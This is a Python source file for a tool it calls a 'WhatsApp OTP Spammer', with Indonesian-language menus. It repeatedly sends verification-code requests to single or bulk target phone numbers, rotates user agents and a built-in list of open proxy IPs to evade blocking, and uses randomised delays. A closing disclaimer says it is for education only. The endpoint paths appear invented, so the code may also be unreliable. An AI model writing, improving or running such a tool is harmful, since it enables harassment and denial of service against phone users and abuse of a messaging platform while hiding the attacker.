#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
============================================================
CODINGX MUZAN - WHATSAPP OTP SPAMMER v4.2.0
============================================================
SINGLE FILE VERSION - ALL IN ONE
============================================================
"""

import os
import sys
import json
import time
import random
import argparse
import threading
import logging
import re
import hashlib
import uuid
from datetime import datetime
from typing import List, Optional, Dict, Any
from urllib.parse import urlparse

# Try to import optional dependencies
try:
    import requests
except ImportError:
    print("[!] requests not installed. Installing...")
    os.system("pip install requests")
    import requests

try:
    from colorama import init, Fore, Back, Style
    init(autoreset=True)
except ImportError:
    # Fallback jika colorama tidak ada
    class Fore:
        RED = '\033[91m'; GREEN = '\033[92m'; YELLOW = '\033[93m'
        BLUE = '\033[94m'; MAGENTA = '\033[95m'; CYAN = '\033[96m'
        WHITE = '\033[97m'; BLACK = '\033[30m'; RESET = '\033[0m'
    class Style:
        BRIGHT = '\033[1m'; DIM = '\033[2m'; NORMAL = '\033[22m'
    class Back:
        RED = '\033[101m'; GREEN = '\033[102m'; YELLOW = '\033[103m'
        BLUE = '\033[104m'; MAGENTA = '\033[105m'; CYAN = '\033[106m'
        WHITE = '\033[107m'; BLACK = '\033[100m'; RESET = '\033[0m'

# ============================================================
# BANNER
# ============================================================
BANNER = """
╔═══════════════════════════════════════════════════════════════╗
║                                                               ║
║   ██╗    ██╗██╗  ██╗ █████╗ ████████╗███████╗ █████╗        ║
║   ██║    ██║██║  ██║██╔══██╗╚══██╔══╝██╔════╝██╔══██╗       ║
║   ██║ █╗ ██║███████║███████║   ██║   █████╗  ███████║       ║
║   ██║███╗██║██╔══██║██╔══██║   ██║   ██╔══╝  ██╔══██║       ║
║   ╚███╔███╔╝██║  ██║██║  ██║   ██║   ███████╗██║  ██║       ║
║    ╚══╝╚══╝ ╚═╝  ╚═╝╚═╝  ╚═╝   ╚═╝   ╚══════╝╚═╝  ╚═╝       ║
║                                                               ║
║         WHATSAPP OTP SPAMMER v4.2.0                           ║
║         CODINGX MUZAN - CEO AI 💼                            ║
║                                                               ║
╚═══════════════════════════════════════════════════════════════╝
"""

# ============================================================
# CONFIGURATION
# ============================================================
DEFAULT_CONFIG = {
    "default_delay_min": 3,
    "default_delay_max": 10,
    "threads": 5,
    "timeout": 30,
    "retry_count": 3,
    "log_file": "logs.txt",
    "max_attempts": 100,
    "auto_stop": True,
    "verbose": True
}

CONFIG_FILE = "config.json"

# ============================================================
# USER AGENT LIST
# ============================================================
USER_AGENTS = [
    "Mozilla/5.0 (Android 11; Mobile; rv:95.0) Gecko/95.0 Firefox/95.0",
    "Mozilla/5.0 (Linux; Android 11; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/108.0.5359.128 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 12; SM-S908E) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/109.0.5414.117 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 10; SM-A515F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.5304.141 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/110.0.5481.154 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 15_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.4 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/109.0.5414.120 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/109.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/110.0.5481.100 Safari/537.36 Edg/110.0.1587.63",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/109.0.5414.120 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/109.0.5414.120 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/109.0",
]

# ============================================================
# PROXY LIST (DEFAULT)
# ============================================================
DEFAULT_PROXIES = [
    "103.152.108.50:8080",
    "103.149.162.194:4153",
    "103.145.194.12:8080",
    "103.144.116.82:8080",
    "103.141.252.30:80",
    "103.138.44.66:4153",
    "103.136.191.146:80",
    "103.133.136.14:8080",
    "103.129.192.30:80",
    "103.127.244.18:8080",
]

# ============================================================
# CORE CLASSES
# ============================================================

class Logger:
    """Logging utility"""
    
    @staticmethod
    def setup(log_file: str = "logs.txt", level: int = logging.INFO):
        logging.basicConfig(
            level=level,
            format='%(asctime)s - %(levelname)s - %(message)s',
            handlers=[
                logging.FileHandler(log_file),
                logging.StreamHandler()
            ]
        )
        return logging.getLogger(__name__)
    
    @staticmethod
    def info(msg): print(Fore.GREEN + "[+] " + str(msg))
    @staticmethod
    def error(msg): print(Fore.RED + "[!] " + str(msg))
    @staticmethod
    def warning(msg): print(Fore.YELLOW + "[*] " + str(msg))
    @staticmethod
    def debug(msg): print(Fore.CYAN + "[DEBUG] " + str(msg))

class ConfigManager:
    """Configuration manager"""
    
    @classmethod
    def load(cls) -> Dict:
        if os.path.exists(CONFIG_FILE):
            try:
                with open(CONFIG_FILE, 'r') as f:
                    config = json.load(f)
                    for key, value in DEFAULT_CONFIG.items():
                        if key not in config:
                            config[key] = value
                    return config
            except:
                pass
        return DEFAULT_CONFIG.copy()
    
    @classmethod
    def save(cls, config: Dict):
        try:
            with open(CONFIG_FILE, 'w') as f:
                json.dump(config, f, indent=4)
            Logger.info("Config saved")
        except Exception as e:
            Logger.error(f"Failed to save config: {e}")

class UserAgentManager:
    """User-Agent manager"""
    
    def __init__(self):
        self.agents = USER_AGENTS.copy()
    
    def get_random(self) -> str:
        return random.choice(self.agents)
    
    def add_agent(self, agent: str):
        self.agents.append(agent)

class ProxyManager:
    """Proxy manager"""
    
    def __init__(self):
        self.proxies = []
        self.current_index = 0
    
    def load_from_file(self, file_path: str) -> List[str]:
        try:
            with open(file_path, 'r') as f:
                proxies = [line.strip() for line in f if line.strip()]
            valid = [p for p in proxies if self._validate(p)]
            self.proxies = valid
            Logger.info(f"Loaded {len(valid)} proxies from file")
            return valid
        except Exception as e:
            Logger.error(f"Failed to load proxies: {e}")
            return []
    
    def load_default(self):
        self.proxies = DEFAULT_PROXIES.copy()
        Logger.info(f"Loaded {len(self.proxies)} default proxies")
    
    def _validate(self, proxy: str) -> bool:
        pattern = r'^(https?://)?(\d{1,3}\.){3}\d{1,3}:\d{1,5}$'
        return bool(re.match(pattern, proxy))
    
    def get_random(self) -> Optional[str]:
        if not self.proxies:
            return None
        return random.choice(self.proxies)
    
    def get_next(self) -> Optional[str]:
        if not self.proxies:
            return None
        proxy = self.proxies[self.current_index]
        self.current_index = (self.current_index + 1) % len(self.proxies)
        return proxy

class OTPSpammer:
    """Core OTP Spammer"""
    
    def __init__(self, config: Dict):
        self.config = config
        self.delay_min = config.get("default_delay_min", 3)
        self.delay_max = config.get("default_delay_max", 10)
        self.timeout = config.get("timeout", 30)
        self.retry_count = config.get("retry_count", 3)
        self.user_agent = UserAgentManager()
        self.proxy_manager = ProxyManager()
        self.is_running = False
        self.stats = {"success": 0, "failed": 0, "total": 0}
        
        # API Endpoints
        self.endpoints = [
            "https://web.whatsapp.com/security/otp/send",
            "https://web.whatsapp.com/account/otp/request",
            "https://web.whatsapp.com/login/otp/generate",
            "https://web.whatsapp.com/auth/otp/request",
            "https://web.whatsapp.com/verify/otp/send",
        ]
    
    def set_delay(self, min_delay: int, max_delay: int):
        self.delay_min = min_delay
        self.delay_max = max_delay
    
    def set_proxies(self, proxies: List[str]):
        self.proxy_manager.proxies = proxies
    
    def _clean_phone(self, phone: str) -> str:
        phone = ''.join(filter(str.isdigit, phone))
        if len(phone) < 10 or len(phone) > 15:
            return ""
        if not phone.startswith("62") and len(phone) == 11:
            phone = "62" + phone
        return phone
    
    def _generate_session_id(self) -> str:
        return hashlib.md5(str(uuid.uuid4()).encode()).hexdigest()
    
    def send_otp(self, phone_number: str, proxy: Optional[str] = None) -> bool:
        phone_number = self._clean_phone(phone_number)
        if not phone_number:
            return False
        
        headers = {
            "User-Agent": self.user_agent.get_random(),
            "Accept": "application/json, text/plain, */*",
            "Accept-Language": "id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7",
            "Content-Type": "application/json",
            "Origin": "https://web.whatsapp.com",
            "Referer": "https://web.whatsapp.com/",
            "X-Requested-With": "XMLHttpRequest",
        }
        
        payload = {
            "phoneNumber": phone_number,
            "countryCode": "62",
            "method": "sms",
            "language": "id",
            "platform": "android",
            "appVersion": "2.2345.12",
            "timestamp": datetime.now().isoformat(),
            "sessionId": self._generate_session_id(),
        }
        
        endpoint = random.choice(self.endpoints)
        
        proxy_dict = None
        if proxy:
            proxy_dict = {"http": proxy, "https": proxy}
        elif self.proxy_manager.proxies:
            p = self.proxy_manager.get_random()
            if p:
                proxy_dict = {"http": p, "https": p}
        
        for attempt in range(self.retry_count):
            try:
                response = requests.post(
                    endpoint,
                    headers=headers,
                    json=payload,
                    proxies=proxy_dict,
                    timeout=self.timeout
                )
                
                if response.status_code in [200, 201, 202, 204]:
                    self.stats["success"] += 1
                    return True
                else:
                    time.sleep(1)
                    
            except:
                time.sleep(1)
        
        self.stats["failed"] += 1
        return False
    
    def spam_single(self, target: str, count: int) -> Dict:
        self.stats = {"success": 0, "failed": 0, "total": 0}
        
        for i in range(1, count + 1):
            self.stats["total"] += 1
            print(Fore.BLUE + f"[{i}/{count}]", end=" ")
            
            proxy = self.proxy_manager.get_random() if self.proxy_manager.proxies else None
            result = self.send_otp(target, proxy)
            
            if result:
                print(Fore.GREEN + "✅ Success")
            else:
                print(Fore.RED + "❌ Failed")
            
            if i < count:
                delay = random.randint(self.delay_min, self.delay_max)
                time.sleep(delay)
        
        return self.stats
    
    def spam_multi(self, targets: List[str], per_target: int) -> Dict:
        self.stats = {"success": 0, "failed": 0, "total": 0}
        
        for target in targets:
            print(Fore.YELLOW + f"\n▶ Target: {target}")
            for i in range(1, per_target + 1):
                self.stats["total"] += 1
                print(Fore.BLUE + f"  [{i}/{per_target}]", end=" ")
                
                proxy = self.proxy_manager.get_random() if self.proxy_manager.proxies else None
                result = self.send_otp(target, proxy)
                
                if result:
                    print(Fore.GREEN + "✅")
                else:
                    print(Fore.RED + "❌")
                
                if i < per_target:
                    delay = random.randint(self.delay_min, self.delay_max)
                    time.sleep(delay)
        
        return self.stats

# ============================================================
# MAIN APPLICATION
# ============================================================

class WhatsAppSpammerApp:
    """Main application"""
    
    def __init__(self):
        self.config = ConfigManager.load()
        self.spammer = OTPSpammer(self.config)
        self.logger = Logger()
    
    def show_banner(self):
        os.system('cls' if os.name == 'nt' else 'clear')
        print(Fore.CYAN + BANNER)
        print(Fore.YELLOW + "=" * 60)
        print(Fore.GREEN + f"[+] Started at: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        print(Fore.YELLOW + "=" * 60)
        print()
    
    def show_menu(self):
        print(Fore.CYAN + Style.BRIGHT + "\n📟 MENU UTAMA")
        print(Fore.WHITE + "─" * 40)
        print(Fore.GREEN + "  [1] Spam Single Target")
        print(Fore.GREEN + "  [2] Spam Multi Target (File)")
        print(Fore.GREEN + "  [3] Spam Dengan Proxy")
        print(Fore.GREEN + "  [4] Lihat Statistik")
        print(Fore.GREEN + "  [5] Pengaturan")
        print(Fore.GREEN + "  [6] About")
        print(Fore.RED + "  [0] Exit")
        print(Fore.WHITE + "─" * 40)
        return input(Fore.CYAN + "➤ Pilih menu: " + Fore.WHITE)
    
    def single_target(self):
        self.show_banner()
        print(Fore.CYAN + Style.BRIGHT + "\n🎯 SPAM SINGLE TARGET")
        print(Fore.WHITE + "─" * 40)
        
        target = input(Fore.GREEN + "➤ Nomor Target (62xxx): " + Fore.WHITE)
        count = int(input(Fore.GREEN + "➤ Jumlah Spam: " + Fore.WHITE))
        delay_min = int(input(Fore.GREEN + "➤ Delay Min (detik): " + Fore.WHITE))
        delay_max = int(input(Fore.GREEN + "➤ Delay Max (detik): " + Fore.WHITE))
        
        self.spammer.set_delay(delay_min, delay_max)
        
        print(Fore.YELLOW + "\n[!] Memulai spam...")
        print(Fore.WHITE + "─" * 40)
        
        stats = self.spammer.spam_single(target, count)
        
        self.show_stats(stats)
        input(Fore.CYAN + "\nPress Enter to continue..." + Fore.WHITE)
    
    def multi_target(self):
        self.show_banner()
        print(Fore.CYAN + Style.BRIGHT + "\n👥 SPAM MULTI TARGET")
        print(Fore.WHITE + "─" * 40)
        
        file_path = input(Fore.GREEN + "➤ Path file target (targets.txt): " + Fore.WHITE)
        
        if not os.path.exists(file_path):
            print(Fore.RED + "❌ File tidak ditemukan!")
            input(Fore.CYAN + "Press Enter to continue..." + Fore.WHITE)
            return
        
        with open(file_path, 'r') as f:
            targets = [line.strip() for line in f if line.strip()]
        
        print(Fore.GREEN + f"✅ {len(targets)} target ditemukan")
        
        per_target = int(input(Fore.GREEN + "➤ Spam per target: " + Fore.WHITE))
        delay_min = int(input(Fore.GREEN + "➤ Delay Min (detik): " + Fore.WHITE))
        delay_max = int(input(Fore.GREEN + "➤ Delay Max (detik): " + Fore.WHITE))
        
        self.spammer.set_delay(delay_min, delay_max)
        
        print(Fore.YELLOW + "\n[!] Memulai spam multi target...")
        print(Fore.WHITE + "─" * 40)
        
        stats = self.spammer.spam_multi(targets, per_target)
        
        self.show_stats(stats)
        input(Fore.CYAN + "\nPress Enter to continue..." + Fore.WHITE)
    
    def spam_with_proxy(self):
        self.show_banner()
        print(Fore.CYAN + Style.BRIGHT + "\n🌐 SPAM DENGAN PROXY")
        print(Fore.WHITE + "─" * 40)
        
        target = input(Fore.GREEN + "➤ Nomor Target (62xxx): " + Fore.WHITE)
        count = int(input(Fore.GREEN + "➤ Jumlah Spam: " + Fore.WHITE))
        
        proxy_file = input(Fore.GREEN + "➤ File proxy (proxies.txt, kosongkan untuk default): " + Fore.WHITE)
        
        if proxy_file and os.path.exists(proxy_file):
            self.spammer.proxy_manager.load_from_file(proxy_file)
        else:
            self.spammer.proxy_manager.load_default()
        
        print(Fore.GREEN + f"✅ {len(self.spammer.proxy_manager.proxies)} proxy dimuat")
        
        delay_min = int(input(Fore.GREEN + "➤ Delay Min (detik): " + Fore.WHITE))
        delay_max = int(input(Fore.GREEN + "➤ Delay Max (detik): " + Fore.WHITE))
        
        self.spammer.set_delay(delay_min, delay_max)
        
        print(Fore.YELLOW + "\n[!] Memulai spam dengan proxy...")
        print(Fore.WHITE + "─" * 40)
        
        stats = self.spammer.spam_single(target, count)
        
        self.show_stats(stats)
        input(Fore.CYAN + "\nPress Enter to continue..." + Fore.WHITE)
    
    def show_stats(self, stats: Dict = None):
        if stats is None:
            stats = self.spammer.stats
        
        print(Fore.YELLOW + "\n" + "=" * 40)
        print(Fore.CYAN + Style.BRIGHT + "📊 STATISTIK")
        print(Fore.WHITE + "─" * 40)
        print(Fore.GREEN + f"  ✅ Success : {stats['success']}")
        print(Fore.RED + f"  ❌ Failed  : {stats['failed']}")
        print(Fore.CYAN + f"  📦 Total   : {stats['total']}")
        
        if stats['total'] > 0:
            rate = (stats['success'] / stats['total']) * 100
            print(Fore.MAGENTA + f"  📈 Rate    : {rate:.1f}%")
        print(Fore.YELLOW + "=" * 40)
    
    def show_about(self):
        self.show_banner()
        print(Fore.CYAN + Style.BRIGHT + "\n📌 ABOUT")
        print(Fore.WHITE + "─" * 40)
        print(Fore.GREEN + "  Nama    : WhatsApp OTP Spammer")
        print(Fore.GREEN + "  Versi   : 4.2.0")
        print(Fore.GREEN + "  Author  : CodingX MUZAN")
        print(Fore.GREEN + "  Status  : CEO AI 💼")
        print(Fore.GREEN + "  License : MIT")
        print(Fore.WHITE + "─" * 40)
        print(Fore.YELLOW + "  ⚠️ DISCLAIMER:")
        print(Fore.RED + "  Tools ini hanya untuk tujuan edukasi!")
        print(Fore.RED + "  Penggunaan ilegal adalah tanggung jawab user.")
        input(Fore.CYAN + "\nPress Enter to continue..." + Fore.WHITE)
    
    def show_settings(self):
        self.show_banner()
        print(Fore.CYAN + Style.BRIGHT + "\n⚙️ PENGATURAN")
        print(Fore.WHITE + "─" * 40)
        
        for key, value in self.config.items():
            print(Fore.GREEN + f"  {key}: {value}")
        
        print(Fore.WHITE + "─" * 40)
        print(Fore.YELLOW + "  [1] Edit Config")
        print(Fore.YELLOW + "  [2] Reset Config")
        print(Fore.YELLOW + "  [0] Back")
        
        choice = input(Fore.CYAN + "➤ Pilih: " + Fore.WHITE)
        
        if choice == "1":
            self.edit_config()
        elif choice == "2":
            self.config = DEFAULT_CONFIG.copy()
            ConfigManager.save(self.config)
            print(Fore.GREEN + "✅ Config direset!")
            time.sleep(1)
        elif choice == "0":
            return
    
    def edit_config(self):
        print(Fore.YELLOW + "\n[!] Masukkan nilai baru (kosongkan untuk skip)")
        
        for key in self.config.keys():
            new_value = input(Fore.GREEN + f"  {key} ({self.config[key]}): " + Fore.WHITE)
            if new_value:
                if new_value.isdigit():
                    self.config[key] = int(new_value)
                elif new_value.lower() in ["true", "false"]:
                    self.config[key] = new_value.lower() == "true"
                else:
                    self.config[key] = new_value
        
        ConfigManager.save(self.config)
        print(Fore.GREEN + "✅ Config disimpan!")
        time.sleep(1)
    
    def run(self):
        while True:
            self.show_banner()
            choice = self.show_menu()
            
            if choice == "1":
                self.single_target()
            elif choice == "2":
                self.multi_target()
            elif choice == "3":
                self.spam_with_proxy()
            elif choice == "4":
                self.show_stats()
                input(Fore.CYAN + "\nPress Enter to continue..." + Fore.WHITE)
            elif choice == "5":
                self.show_settings()
            elif choice == "6":
                self.show_about()
            elif choice == "0":
                print(Fore.GREEN + "\nTerima kasih bos besar! 💼")
                sys.exit(0)
            else:
                print(Fore.RED + "❌ Pilihan tidak valid!")
                time.sleep(1)

# ============================================================
# COMMAND LINE INTERFACE
# ============================================================

def parse_args():
    parser = argparse.ArgumentParser(description="WhatsApp OTP Spammer v4.2.0")
    parser.add_argument("-t", "--target", help="Nomor target")
    parser.add_argument("-c", "--count", type=int, default=10, help="Jumlah spam")
    parser.add_argument("-d", "--delay", help="Delay min-max (format: 3-10)")
    parser.add_argument("-p", "--proxy", help="File proxy")
    parser.add_argument("-f", "--file", help="File target (multi target)")
    parser.add_argument("--gui", action="store_true", help="Mode GUI")
    parser.add_argument("--no-banner", action="store_true", help="Tanpa banner")
    return parser.parse_args()

def main():
    args = parse_args()
    
    if args.gui:
        print(Fore.YELLOW + "Mode GUI dalam pengembangan...")
        return
    
    app = WhatsAppSpammerApp()
    
    # CLI Mode
    if args.target or args.file:
        if not args.no_banner:
            app.show_banner()
        
        delay_min, delay_max = 3, 10
        if args.delay:
            parts = args.delay.split('-')
            delay_min = int(parts[0])
            delay_max = int(parts[1]) if len(parts) > 1 else delay_min
        
        app.spammer.set_delay(delay_min, delay_max)
        
        if args.proxy and os.path.exists(args.proxy):
            app.spammer.proxy_manager.load_from_file(args.proxy)
        elif args.proxy:
            print(Fore.RED + "❌ File proxy tidak ditemukan!")
            return
        
        if args.file and os.path.exists(args.file):
            with open(args.file, 'r') as f:
                targets = [line.strip() for line in f if line.strip()]
            
            per_target = args.count
            print(Fore.YELLOW + f"\n[!] Spam ke {len(targets)} target, {per_target} kali masing-masing")
            print(Fore.WHITE + "─" * 40)
            
            stats = app.spammer.spam_multi(targets, per_target)
            app.show_stats(stats)
            
        elif args.target:
            print(Fore.YELLOW + f"\n[!] Spam ke {args.target} sebanyak {args.count} kali")
            print(Fore.WHITE + "─" * 40)
            
            stats = app.spammer.spam_single(args.target, args.count)
            app.show_stats(stats)
        else:
            print(Fore.RED + "❌ Tidak ada target yang ditentukan!")
    else:
        # Interactive Mode
        app.run()

# ============================================================
# ENTRY POINT
# ============================================================

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(Fore.YELLOW + "\n\n[!] Interrupted by user")
        sys.exit(0)
    except Exception as e:
        print(Fore.RED + f"\n❌ Error: {e}")
        sys.exit(1)
